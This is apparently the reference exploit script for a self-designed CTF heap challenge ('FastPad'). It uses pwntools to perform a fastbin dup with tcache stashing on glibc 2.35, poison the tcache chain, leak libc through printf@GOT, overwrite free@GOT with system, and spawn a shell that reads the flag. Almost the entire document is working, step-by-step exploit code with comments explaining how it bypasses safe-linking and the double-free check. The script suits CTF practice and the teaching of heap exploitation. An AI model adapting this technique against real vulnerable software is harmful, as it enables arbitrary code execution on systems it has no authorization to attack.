#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
FastPad (2B extra self-designed heap challenge) -- reference exploit
====================================================================
Technique: fastbin dup (glibc 2.35, tcache stashing) -> tcache chain poison
           -> arbitrary R/W through the global note table -> GOT leak+overwrite.

Key glibc facts used:
  * free() 只有在对应 tcache bin 已满 (7/7) 时才会把 chunk 放进 fastbin，
    所以必须先 free 7 个同 size chunk 填满 tcache。
  * fastbin 的双重释放检测只比较链头 (old == p)，free(A), free(B), free(A)
    即可把 A 重复挂进 fastbin。
  * fastbin 的 fd 是 safe-linking 保护的 ((&fd >> 12) ^ next)，需要堆地址。
  * malloc 从 fastbin 取到第一个 victim 后，会把同 bin 里剩下的 chunk 塞回
    tcache (_int_malloc 的 tcache stashing)。由于 A 在 fastbin 里出现两次，
    这个 stash 循环会把 A 也塞进 tcache —— 于是出现「A 既被返回给调用者、
    又在 tcache 链里」的重叠。改写 A->next 就能投毒 tcache 链，而
    tcache_get 只检查对齐、不检查 size，因此可以把 malloc 引到任意地址。
"""
from pwn import *
import re, sys

context(arch='amd64', os='linux', log_level='info')

HERE = os.path.dirname(os.path.abspath(__file__))
CHAL = os.path.join(HERE, '..', 'challenge')
os.chdir(CHAL)
elf = ELF('./fastpad', checksec=False)
libc = ELF('./libc.so.6', checksec=False)

NOTES = elf.sym['notes']          # &notes[0] in .bss, 16-byte aligned
GOT_PRINTF = elf.got['printf']
GOT_FREE = elf.got['free']

SIZE = 0x60                        # chunk size 0x70 -> fastbin index 5


def prot(pos, ptr):
    """glibc safe-linking: PROTECT_PTR(pos, ptr) = (pos >> 12) ^ ptr"""
    return (pos >> 12) ^ ptr


class Pad:
    def __init__(self):
        self.p = process('./fastpad')

    def create(self, idx, size, content):
        p = self.p
        p.recvuntil(b'> ')
        p.sendline(b'1')
        p.recvuntil(b'index: ')
        p.sendline(str(idx).encode())
        p.recvuntil(b'size: ')
        p.sendline(str(size).encode())
        line = p.recvline()
        m = re.search(rb'@ (0x[0-9a-f]+)', line)
        addr = int(m.group(1), 16)
        p.recvuntil(b'content: ')
        p.send(content)
        p.recvuntil(b'[+] done')
        return addr

    def edit(self, idx, length, content):
        p = self.p
        p.recvuntil(b'> ')
        p.sendline(b'2')
        p.recvuntil(b'index: ')
        p.sendline(str(idx).encode())
        p.recvuntil(b'length: ')
        p.sendline(str(length).encode())
        p.recvuntil(b'content: ')
        p.send(content)
        p.recvuntil(b'[+] done')

    def show(self, idx, n):
        p = self.p
        p.recvuntil(b'> ')
        p.sendline(b'3')
        p.recvuntil(b'index: ')
        p.sendline(str(idx).encode())
        p.recvuntil(b'bytes):\n')
        data = p.recvn(n + 1)[:n]
        return data

    def delete(self, idx):
        p = self.p
        p.recvuntil(b'> ')
        p.sendline(b'4')
        p.recvuntil(b'index: ')
        p.sendline(str(idx).encode())
        p.recvuntil(b'deleted')


def main():
    io = Pad()
    p = io.p

    # ---- step 1: 9 chunks of size 0x60; idx7 = A, idx8 = B ----
    addrs = {}
    for i in range(9):
        addrs[i] = io.create(i, SIZE, bytes([0x41 + i]) * SIZE)
    A = addrs[7]
    B = addrs[8]
    log.info('A (idx7) = %#x', A)
    log.info('B (idx8) = %#x', B)
    log.info('gap B-A  = %#x', B - A)

    # a separate chunk that will hold "/bin/sh"
    binsh = io.create(9, 0x20, b'/bin/sh\x00'.ljust(0x20, b'\x00'))
    log.info('/bin/sh chunk = %#x', binsh)

    # ---- step 2: 填满 0x70 tcache bin (7/7) ----
    for i in range(7):
        io.delete(i)
    log.info('tcache[0x70] is now full (7/7)')

    # ---- step 3: fastbin dup: free(A), free(B), free(A) ----
    io.delete(7)          # A -> fastbin
    io.delete(8)          # B -> fastbin, B->fd = A
    io.delete(7)          # A again: fastbin top is B != A, double-free check passes
    log.info('fastbin[0x70] = A -> B -> A')

    # ---- step 4: drain tcache (7 mallocs) so the next malloc reaches fastbin ----
    for i in range(10, 17):
        io.create(i, SIZE, b'D' * SIZE)
    log.info('tcache drained, tcache count = 0')

    # ---- step 5: malloc from fastbin.  victim A is returned AND stashed in tcache.
    #            We immediately overwrite A->next (safe-linked) with the target.
    io.create(17, SIZE, p64(prot(A, NOTES)).ljust(SIZE, b'\x00'))
    log.info('A returned; A->next poisoned -> %#x (protected)', NOTES)

    # ---- step 6: tcache pops B, then A, then the poisoned target ----
    io.create(18, SIZE, b'E' * SIZE)                    # B
    io.create(19, SIZE, b'F' * SIZE)                    # A (dup)
    fake = p64(GOT_PRINTF) + p64(GOT_FREE) + p64(binsh) + b'\x00' * (SIZE - 24)
    io.create(20, SIZE, fake)                           # malloc() == &notes[0]
    log.info('malloc() returned &notes[0] = %#x', NOTES)

    # ---- step 7: libc leak by showing notes[0] == &printf@GOT ----
    leak = u64(io.show(0, SIZE)[:8])
    log.info('printf@GOT = %#x', leak)
    libc_base = leak - libc.sym['printf']
    system = libc_base + libc.sym['system']
    log.info('libc base   = %#x', libc_base)
    log.info('system      = %#x', system)

    # ---- step 8: free@GOT = system (arbitrary write through notes[1]) ----
    io.edit(1, 8, p64(system))

    # ---- step 9: free("/bin/sh") -> system("/bin/sh") ----
    # 注意：free@GOT 已经是 system，free(notes[2]) 会直接起一个 shell，
    # 程序自身的 "[+] note 2 deleted" 要等 shell 退出后才会打印，因此这里
    # 不等待 delete 的提示，直接喂 shell 命令。
    p.recvuntil(b'> ')
    p.sendline(b'4')
    p.recvuntil(b'index: ')
    p.sendline(b'2')
    time.sleep(0.2)
    p.sendline(b'cat flag.txt; exit')
    out = p.recvall(timeout=5)
    sys.stdout.buffer.write(out)
    p.close()
    if b'flag{' in out:
        log.success('flag captured')
        return 0
    log.failure('no flag')
    return 1


if __name__ == '__main__':
    sys.exit(main())
